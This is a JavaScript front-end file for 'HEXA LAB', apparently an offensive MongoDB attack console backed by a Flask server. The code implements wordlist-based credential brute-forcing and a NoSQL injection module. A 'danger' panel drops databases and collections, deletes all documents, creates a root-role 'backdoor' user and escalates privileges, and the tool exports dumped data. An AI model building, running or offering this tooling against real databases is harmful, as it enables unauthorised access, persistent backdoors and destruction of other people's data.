/* ═══════════════════════════════════════════════
   HEXA LAB — app.js
   All Flask endpoints return: { status: "ok"|"error", data: ..., message: "..." }
   ═══════════════════════════════════════════════ */

// ── STATE ──────────────────────────────────────
const STATE = {
  connected: false,
  config: {
    ip: '127.0.0.1', port: '27017',
    username: '', password: '',
    authRequired: false, authDb: 'admin',
    userList: [], passList: []
  },
  selectedModule: null,
  running: false,
  stopRequested: false,
  currentDocs: [],
  selectedDoc: null,
  currentDb: null,
  currentCol: null,
};

// ── INIT ───────────────────────────────────────
document.addEventListener('DOMContentLoaded', () => {
  loadConfigFromStorage();
  updateConfigSummary();
  setupFileDrops();
});

// ── NAVIGATION ─────────────────────────────────
document.querySelectorAll('.nav-item').forEach(btn => {
  btn.addEventListener('click', () => {
    const tab = btn.dataset.tab;
    if (btn.classList.contains('locked')) {
      toast('Connect first to unlock Access tab', 'warn'); return;
    }
    document.querySelectorAll('.nav-item').forEach(b => b.classList.remove('active'));
    document.querySelectorAll('.tab-panel').forEach(p => p.classList.remove('active'));
    btn.classList.add('active');
    document.getElementById('tab-' + tab).classList.add('active');
    if (tab === 'access') { refreshDbs(); }
  });
});

// ── CONFIG ─────────────────────────────────────
function saveConfig() {
  STATE.config.ip          = val('cfgIp')        || '127.0.0.1';
  STATE.config.port        = val('cfgPort')       || '27017';
  STATE.config.username    = val('cfgUsername');
  STATE.config.password    = val('cfgPassword');
  STATE.config.authRequired= document.getElementById('cfgAuthRequired').checked;
  STATE.config.authDb      = val('cfgAuthDb')     || 'admin';
  STATE.config.userList    = val('cfgUserList').split('\n').map(s=>s.trim()).filter(Boolean);
  STATE.config.passList    = val('cfgPassList').split('\n').map(s=>s.trim()).filter(Boolean);
  localStorage.setItem('hexa_config', JSON.stringify(STATE.config));
  updateConfigSummary();
  toast('Config saved', 'ok');
}

function resetConfig() {
  ['cfgIp','cfgPort','cfgUsername','cfgPassword','cfgAuthDb','cfgUserList','cfgPassList']
    .forEach(id => document.getElementById(id).value = '');
  document.getElementById('cfgAuthRequired').checked = false;
  localStorage.removeItem('hexa_config');
  toast('Config reset');
}

function loadConfigFromStorage() {
  const saved = localStorage.getItem('hexa_config');
  if (!saved) return;
  try {
    const c = JSON.parse(saved);
    Object.assign(STATE.config, c);
    set('cfgIp', c.ip); set('cfgPort', c.port);
    set('cfgUsername', c.username); set('cfgPassword', c.password);
    set('cfgAuthDb', c.authDb);
    document.getElementById('cfgAuthRequired').checked = !!c.authRequired;
    set('cfgUserList', (c.userList||[]).join('\n'));
    set('cfgPassList', (c.passList||[]).join('\n'));
  } catch(e) {}
}

function updateConfigSummary() {
  const c = STATE.config;
  set('sumHost',     c.ip    || '—');
  set('sumPort',     c.port  || '—');
  set('sumModule',   STATE.selectedModule || '—');
  set('sumWordlist', c.userList?.length
    ? `${c.userList.length} users / ${c.passList?.length||0} passes` : '—');
  set('statusHost',  c.ip && c.port ? `${c.ip}:${c.port}` : '—');
}

// ── FILE DROPS ─────────────────────────────────
function setupFileDrops() {
  setupFileDrop('userFileDrop', 'userFileInput', 'userFileName', 'cfgUserList');
  setupFileDrop('passFileDrop', 'passFileInput', 'passFileName', 'cfgPassList');
}

function setupFileDrop(dropId, inputId, nameId, textareaId) {
  const drop = document.getElementById(dropId);
  const input = document.getElementById(inputId);

  input.addEventListener('change', e => {
    readFile(e.target.files[0], nameId, textareaId);
  });

  ['dragenter','dragover'].forEach(ev => drop.addEventListener(ev, e => {
    e.preventDefault(); drop.style.borderColor = 'var(--accent)';
  }));
  ['dragleave','drop'].forEach(ev => drop.addEventListener(ev, e => {
    e.preventDefault(); drop.style.borderColor = '';
  }));
  drop.addEventListener('drop', e => {
    const file = e.dataTransfer.files[0];
    if (file) readFile(file, nameId, textareaId);
  });
}

function readFile(file, nameId, textareaId) {
  if (!file) return;
  const reader = new FileReader();
  reader.onload = e => {
    document.getElementById(textareaId).value = e.target.result;
    document.getElementById(nameId).textContent = file.name;
    toast(`Loaded: ${file.name}`, 'ok');
  };
  reader.readAsText(file);
}

// ── AUTH MODULE SELECTION ──────────────────────
function selectModule(mod) {
  STATE.selectedModule = mod;
  document.querySelectorAll('.module-card').forEach(c => c.classList.remove('selected'));
  const map = { direct:'modDirect', bruteforce:'modBrute', nosql:'modNoSQL', anon:'modAnon' };
  document.getElementById(map[mod])?.classList.add('selected');

  const labels = {
    direct: 'direct_login.py',
    bruteforce: 'bruteforce.py',
    nosql: 'nosql_injection.py',
    anon: 'anon_access.py'
  };
  set('authModuleLabel', labels[mod] || mod);
  set('sumModule', mod);
  document.getElementById('bruteOptions').style.display = mod === 'bruteforce' ? 'block' : 'none';
  document.getElementById('runBtn').disabled = false;
  updateConfigSummary();
}

// ── RUN AUTH MODULE ────────────────────────────
async function runAuthModule() {
  if (!STATE.selectedModule) { toast('Select a module first', 'warn'); return; }
  if (STATE.running) return;

  const c = STATE.config;
  const term = document.getElementById('authTerminal');
  const runBtn = document.getElementById('runBtn');
  const stopBtn = document.getElementById('stopBtn');

  STATE.running = true;
  STATE.stopRequested = false;
  runBtn.style.display = 'none';
  stopBtn.style.display = 'inline-flex';

  clearTerminal('authTerminal');
  termLine('authTerminal', `[*] Module: ${STATE.selectedModule}`, 'info');
  termLine('authTerminal', `[*] Target: ${c.ip}:${c.port}`, 'info');

  const progressWrap = document.getElementById('progressWrap');

  if (STATE.selectedModule === 'bruteforce') {
    progressWrap.style.display = 'block';
    await runBruteforce();
  } else {
    progressWrap.style.display = 'none';
    await runSingleModule();
  }

  STATE.running = false;
  runBtn.style.display = 'inline-flex';
  stopBtn.style.display = 'none';
}

async function runSingleModule() {
  const c = STATE.config;
  const mod = STATE.selectedModule;

  termLine('authTerminal', `[*] Sending request...`, 'dim');

  try {
    const res = await api('/auth/run', {
      method: mod, ip: c.ip, port: c.port,
      username: c.username, password: c.password,
      auth_required: c.authRequired, auth_db: c.authDb
    });

    if (res.status === 'ok') {
      termLine('authTerminal', `[+] SUCCESS — ${res.message || 'Connected'}`, 'hit');
      setConnected(true);
      toast('Access granted!', 'ok');
    } else {
      termLine('authTerminal', `[-] FAILED — ${res.message || 'Authentication failed'}`, 'err');
    }
  } catch(e) {
    termLine('authTerminal', `[!] Error: ${e.message}`, 'err');
  }
}

async function runBruteforce() {
  const c = STATE.config;
  const users = c.userList.length ? c.userList : [c.username].filter(Boolean);
  const passes = c.passList.length ? c.passList : [c.password].filter(Boolean);
  const stopFirst = document.getElementById('bruteStopFirst').checked;
  const delay = parseInt(val('bruteDelay')) || 0;
  const total = users.length * passes.length;
  let tried = 0;

  if (!users.length || !passes.length) {
    termLine('authTerminal', '[!] No wordlists configured — set usernames/passwords in Config', 'err');
    return;
  }

  termLine('authTerminal', `[*] ${users.length} users × ${passes.length} passwords = ${total} combinations`, 'dim');

  outer:
  for (const user of users) {
    for (const pass of passes) {
      if (STATE.stopRequested) {
        termLine('authTerminal', '[!] Stopped by user', 'warn'); break outer;
      }

      tried++;
      setProgress(tried, total, `${tried}/${total} — trying ${user}:${pass}`);

      try {
        const res = await api('/auth/brute', {
          ip: c.ip, port: c.port, auth_db: c.authDb,
          username: user, password: pass
        });

        if (res.status === 'ok') {
          termLine('authTerminal', `[+] HIT → ${user} : ${pass}`, 'hit');
          STATE.config.username = user;
          STATE.config.password = pass;
          setConnected(true);
          if (stopFirst) { termLine('authTerminal', '[*] Stopping on first hit', 'info'); break outer; }
        } else {
          termLine('authTerminal', `[-] ${user}:${pass} — failed`, 'dim');
        }
      } catch(e) {
        termLine('authTerminal', `[!] ${e.message}`, 'err');
      }

      if (delay > 0) await sleep(delay);
    }
  }

  setProgress(total, total, 'Done');
  termLine('authTerminal', `[*] Finished. ${tried} attempts.`, 'info');
}

function stopAttack() {
  STATE.stopRequested = true;
}

// ── ACCESS TAB ─────────────────────────────────
function switchAccess(btn, panel) {
  document.querySelectorAll('.access-tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.access-panel').forEach(p => p.classList.remove('active'));
  btn.classList.add('active');
  document.getElementById('access-' + panel).classList.add('active');
}

async function refreshDbs() {
  try {
    const res = await api('/db/list');
    const sel = document.getElementById('dbSelect');
    sel.innerHTML = '<option value="">— select —</option>';
    (res.data || []).forEach(db => {
      const opt = document.createElement('option');
      opt.value = opt.textContent = db;
      sel.appendChild(opt);
    });
    loadAllDbs();
  } catch(e) { toast('Could not load databases', 'err'); }
}

async function loadCollections() {
  const db = document.getElementById('dbSelect').value;
  STATE.currentDb = db;
  const sel = document.getElementById('colSelect');
  sel.innerHTML = '<option value="">— select —</option>';
  if (!db) return;

  try {
    const res = await api('/db/collections', { db });
    (res.data || []).forEach(col => {
      const opt = document.createElement('option');
      opt.value = opt.textContent = col;
      sel.appendChild(opt);
    });
  } catch(e) { toast('Could not load collections', 'err'); }
}

async function loadDocuments() {
  const db  = document.getElementById('dbSelect').value;
  const col = document.getElementById('colSelect').value;
  STATE.currentDb = db; STATE.currentCol = col;
  if (!db || !col) return;

  let filter = {};
  try { filter = JSON.parse(val('filterQuery') || '{}'); } catch(e) {}

  try {
    const res = await api('/db/documents', { db, col, filter });
    STATE.currentDocs = res.data || [];
    renderTable(STATE.currentDocs);
    set('docCount', `${STATE.currentDocs.length} document(s)`);
  } catch(e) { toast('Could not load documents', 'err'); }
}

function renderTable(docs) {
  const head = document.getElementById('dataTableHead');
  const body = document.getElementById('dataTableBody');

  if (!docs.length) {
    head.innerHTML = '';
    body.innerHTML = '<tr><td colspan="99" class="table-empty">No documents found.</td></tr>';
    return;
  }

  // Collect all keys
  const keys = [...new Set(docs.flatMap(d => Object.keys(d)))].slice(0, 10);

  head.innerHTML = '<tr>' + keys.map(k => `<th>${k}</th>`).join('') + '</tr>';
  body.innerHTML = docs.map((doc, i) =>
    `<tr onclick="selectDoc(${i})">${keys.map(k => `<td title="${esc(doc[k])}">${esc(doc[k])}</td>`).join('')}</tr>`
  ).join('');
}

function selectDoc(i) {
  STATE.selectedDoc = STATE.currentDocs[i];
  document.querySelectorAll('#dataTableBody tr').forEach((r,j) =>
    r.classList.toggle('selected', j === i));
  const detail = document.getElementById('docDetail');
  detail.style.display = 'block';
  document.getElementById('docJson').textContent = JSON.stringify(STATE.selectedDoc, null, 2);
  document.getElementById('deleteDocId').value = STATE.selectedDoc._id || '';
}

function closeDocDetail() {
  document.getElementById('docDetail').style.display = 'none';
  STATE.selectedDoc = null;
}

async function deleteDoc() {
  if (!STATE.selectedDoc) return;
  if (!confirm('Delete this document?')) return;
  try {
    const res = await api('/db/delete_doc', {
      db: STATE.currentDb, col: STATE.currentCol,
      doc_id: STATE.selectedDoc._id
    });
    if (res.status === 'ok') { toast('Document deleted', 'ok'); closeDocDetail(); loadDocuments(); }
    else toast(res.message, 'err');
  } catch(e) { toast(e.message, 'err'); }
}

function editDoc() {
  const doc = STATE.selectedDoc;
  if (!doc) return;
  set('insertDoc', JSON.stringify(doc, null, 2));
  document.querySelectorAll('.access-tab').forEach(t => t.classList.remove('active'));
  document.querySelectorAll('.access-panel').forEach(p => p.classList.remove('active'));
  document.querySelector('[data-access="insert"]').classList.add('active');
  document.getElementById('access-insert').classList.add('active');
}

// ── INSERT ─────────────────────────────────────
async function insertDocument() {
  const raw = val('insertDoc');
  if (!raw) { toast('Enter a JSON document', 'warn'); return; }
  let doc;
  try { doc = JSON.parse(raw); } catch(e) { toast('Invalid JSON', 'err'); return; }

  try {
    const res = await api('/db/insert', {
      db: STATE.currentDb, col: STATE.currentCol, doc
    });
    if (res.status === 'ok') {
      termLine('insertTerminal', `[+] Inserted: ${res.data?.inserted_id || 'ok'}`, 'hit');
      toast('Document inserted', 'ok');
      loadDocuments();
    } else {
      termLine('insertTerminal', `[-] ${res.message}`, 'err');
    }
  } catch(e) { termLine('insertTerminal', `[!] ${e.message}`, 'err'); }
}

// ── USERS / DBS ────────────────────────────────
async function loadAllDbs() {
  try {
    const res = await api('/db/list_detail');
    const list = document.getElementById('dbList');
    list.innerHTML = '';
    (res.data || []).forEach(db => {
      const el = document.createElement('div');
      el.className = 'list-item';
      el.innerHTML = `<span class="list-item-name">${esc(db.name)}</span><span class="list-item-meta">${db.sizeOnDisk ? fmtBytes(db.sizeOnDisk) : ''}</span>`;
      list.appendChild(el);
    });
  } catch(e) { toast('Could not load DB list', 'err'); }
}

async function loadAllUsers() {
  try {
    const res = await api('/db/users');
    const list = document.getElementById('userList');
    list.innerHTML = '';
    (res.data || []).forEach(u => {
      const el = document.createElement('div');
      el.className = 'list-item';
      el.innerHTML = `<span class="list-item-name">${esc(u.user)}</span><span class="list-item-meta">${esc(u.db || '')}</span>`;
      list.appendChild(el);
    });
  } catch(e) { toast('Could not load users', 'err'); }
}

// ── NOSQL INJECT ───────────────────────────────
function updateInjectPreview() {
  const field   = val('injectField')   || 'username';
  const selVal  = val('injectPayload');
  const custom  = document.getElementById('customPayloadWrap');

  if (selVal === 'custom') {
    custom.style.display = 'block';
    const cp = val('customPayload') || '{}';
    set('injectPreview', `{ "${field}": ${cp} }`);
  } else {
    custom.style.display = 'none';
    set('injectPreview', `{ "${field}": ${selVal} }`);
  }
}

document.getElementById('injectField')?.addEventListener('input', updateInjectPreview);

async function runInjection() {
  const field = val('injectField') || 'username';
  let payload;
  if (val('injectPayload') === 'custom') {
    try { payload = JSON.parse(val('customPayload')); } catch(e) { toast('Invalid JSON payload', 'err'); return; }
  } else {
    try { payload = JSON.parse(val('injectPayload')); } catch(e) { toast('Bad payload', 'err'); return; }
  }

  clearTerminal('injectTerminal');
  termLine('injectTerminal', `[*] Injecting: { "${field}": ${JSON.stringify(payload)} }`, 'info');

  try {
    const res = await api('/db/inject', {
      db: STATE.currentDb, col: STATE.currentCol,
      field, payload
    });
    if (res.status === 'ok') {
      termLine('injectTerminal', `[+] ${res.data?.count || 0} document(s) matched`, 'hit');
      if (res.data?.docs) {
        res.data.docs.forEach(d => termLine('injectTerminal', JSON.stringify(d), 'term-line'));
      }
    } else {
      termLine('injectTerminal', `[-] ${res.message}`, 'err');
    }
  } catch(e) { termLine('injectTerminal', `[!] ${e.message}`, 'err'); }
}

// ── HELPERS ────────────────────────────────
function val(id) {
  return document.getElementById(id)?.value?.trim();
}

// ── DANGER ACTIONS ────────────────────────────────

async function dangerDeleteDoc() {
  const id = val('dangerDeleteDocId');

  if (!id) {
    toast('Enter a document ID', 'warn');
    return;
  }

  if (!confirm(`Delete document ${id}?`)) return;

  await dangerCall('/db/delete_doc', {
    db: STATE.currentDb,
    col: STATE.currentCol,
    doc_id: id
  });

  loadDocuments();
}

async function dangerDeleteAll() {
  if (!STATE.currentCol) {
    toast('Select a collection first', 'warn');
    return;
  }

  if (!confirm(`Delete ALL documents in ${STATE.currentCol}? This cannot be undone.`)) return;

  await dangerCall('/db/delete_all', {
    db: STATE.currentDb,
    col: STATE.currentCol
  });

  loadDocuments();
}

async function dangerDropCollection() {
  if (!STATE.currentCol) {
    toast('Select a collection first', 'warn');
    return;
  }

  if (!confirm(`Drop collection "${STATE.currentCol}"? This cannot be undone.`)) return;

  await dangerCall('/db/drop_collection', {
    db: STATE.currentDb,
    col: STATE.currentCol
  });

  loadCollections();
}

async function dangerDropDatabase() {
  if (!STATE.currentDb) {
    toast('Select a database first', 'warn');
    return;
  }

  if (!confirm(`Drop database "${STATE.currentDb}"? ALL data will be permanently lost.`)) return;

  await dangerCall('/db/drop_database', {
    db: STATE.currentDb
  });

  refreshDbs();
}

async function dangerBackdoor() {
  const user = val('dangerBackdoorUser');
  const pass = val('dangerBackdoorPass');

  if (!user || !pass) {
    toast('Enter username and password', 'warn');
    return;
  }

  await dangerCall('/db/create_user', {
    username: user,
    password: pass,
    role: 'root'
  });
}

async function dangerEscalate() {
  const user = val('dangerEscalateUser');

  if (!user) {
    toast('Enter a username', 'warn');
    return;
  }

  if (!confirm(`Escalate privileges for "${user}"?`)) return;

  await dangerCall('/db/escalate', {
    username: user
  });
}

// ── CORE CALL ────────────────────────────────

async function dangerCall(endpoint, body) {
  clearTerminal('dangerTerminal');
  termLine('dangerTerminal', `[*] → ${endpoint}`, 'info');

  try {
    const res = await api(endpoint, body);

    if (res.status === 'ok') {
      termLine('dangerTerminal', `[+] ${res.message || 'Done'}`, 'hit');
      toast(res.message || 'Done', 'ok');
    } else {
      termLine('dangerTerminal', `[-] ${res.message}`, 'err');
      toast(res.message, 'err');
    }
  } catch (e) {
    termLine('dangerTerminal', `[!] ${e.message}`, 'err');
    toast(e.message, 'err');
  }
}

// ── DOWNLOAD ───────────────────────────────────
function toggleDownload() {
  const dd = document.getElementById('downloadDropdown');
  dd.classList.toggle('open');
  document.addEventListener('click', e => {
    if (!e.target.closest('.download-wrap')) dd.classList.remove('open');
  }, { once: true });
}

function downloadData(fmt) {
  document.getElementById('downloadDropdown').classList.remove('open');
  const docs = STATE.currentDocs;
  if (!docs.length) { toast('No data to export', 'warn'); return; }

  let content, mime, ext;

  if (fmt === 'json') {
    content = JSON.stringify(docs, null, 2);
    mime = 'application/json'; ext = 'json';
  } else if (fmt === 'csv') {
    const keys = [...new Set(docs.flatMap(d => Object.keys(d)))];
    const rows = [keys.join(','), ...docs.map(d => keys.map(k => `"${String(d[k]||'').replace(/"/g,'""')}"`).join(','))];
    content = rows.join('\n');
    mime = 'text/csv'; ext = 'csv';
  } else {
    content = docs.map(d => JSON.stringify(d)).join('\n');
    mime = 'text/plain'; ext = 'txt';
  }

  const a = document.createElement('a');
  a.href = URL.createObjectURL(new Blob([content], { type: mime }));
  a.download = `${STATE.currentCol || 'export'}_${Date.now()}.${ext}`;
  a.click();
  toast(`Exported as .${ext}`, 'ok');
}

// ── CONNECTION STATE ───────────────────────────
function setConnected(connected) {
  STATE.connected = connected;
  const dot   = document.getElementById('statusDot');
  const label = document.getElementById('statusLabel');
  const accessBtn = document.getElementById('navAccess');

  if (connected) {
    dot.className = 'status-dot connected';
    label.textContent = 'Connected';
    accessBtn.classList.remove('locked');
  } else {
    dot.className = 'status-dot error';
    label.textContent = 'Disconnected';
    accessBtn.classList.add('locked');
  }
}

// ── API HELPER ─────────────────────────────────
async function api(endpoint, body = null) {
  const opts = {
    method: body ? 'POST' : 'GET',
    headers: { 'Content-Type': 'application/json' }
  };
  if (body) opts.body = JSON.stringify({ ...body, ...STATE.config });

  const res = await fetch(endpoint, opts);
  if (!res.ok) throw new Error(`HTTP ${res.status}`);
  return res.json();
}

// ── TERMINAL HELPERS ───────────────────────────
function termLine(termId, text, cls = '') {
  const term = document.getElementById(termId);
  if (!term) return;
  const line = document.createElement('div');
  line.className = 'term-line ' + cls;
  line.textContent = text;
  term.appendChild(line);
  term.scrollTop = term.scrollHeight;
}

function clearTerminal(termId) {
  const t = document.getElementById(termId);
  if (t) t.innerHTML = '';
}

function clearAuthTerminal() { clearTerminal('authTerminal'); }

function setProgress(current, total, label) {
  const pct = total ? Math.round((current / total) * 100) : 0;
  document.getElementById('progressBar').style.width = pct + '%';
  document.getElementById('progressLabel').textContent = label || pct + '%';
}

// ── UTILITY ────────────────────────────────────
let _toastTimer;
function toast(msg, type = '') {
  const el = document.getElementById('toast');
  el.textContent = msg;
  el.className = 'toast show' + (type ? ' ' + type : '');
  clearTimeout(_toastTimer);
  _toastTimer = setTimeout(() => { el.className = 'toast'; }, 2800);
}

function val(id) { return document.getElementById(id)?.value || ''; }
function set(id, v) {
  const el = document.getElementById(id);
  if (!el) return;
  if ('value' in el && el.tagName !== 'DIV' && el.tagName !== 'SPAN' && el.tagName !== 'STRONG') el.value = v;
  else el.textContent = v;
}
function esc(v) {
  if (v === null || v === undefined) return '';
  return String(v).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
function sleep(ms) { return new Promise(r => setTimeout(r, ms)); }
function fmtBytes(b) {
  if (b < 1024) return b + ' B';
  if (b < 1048576) return (b/1024).toFixed(1) + ' KB';
  return (b/1048576).toFixed(1) + ' MB';
}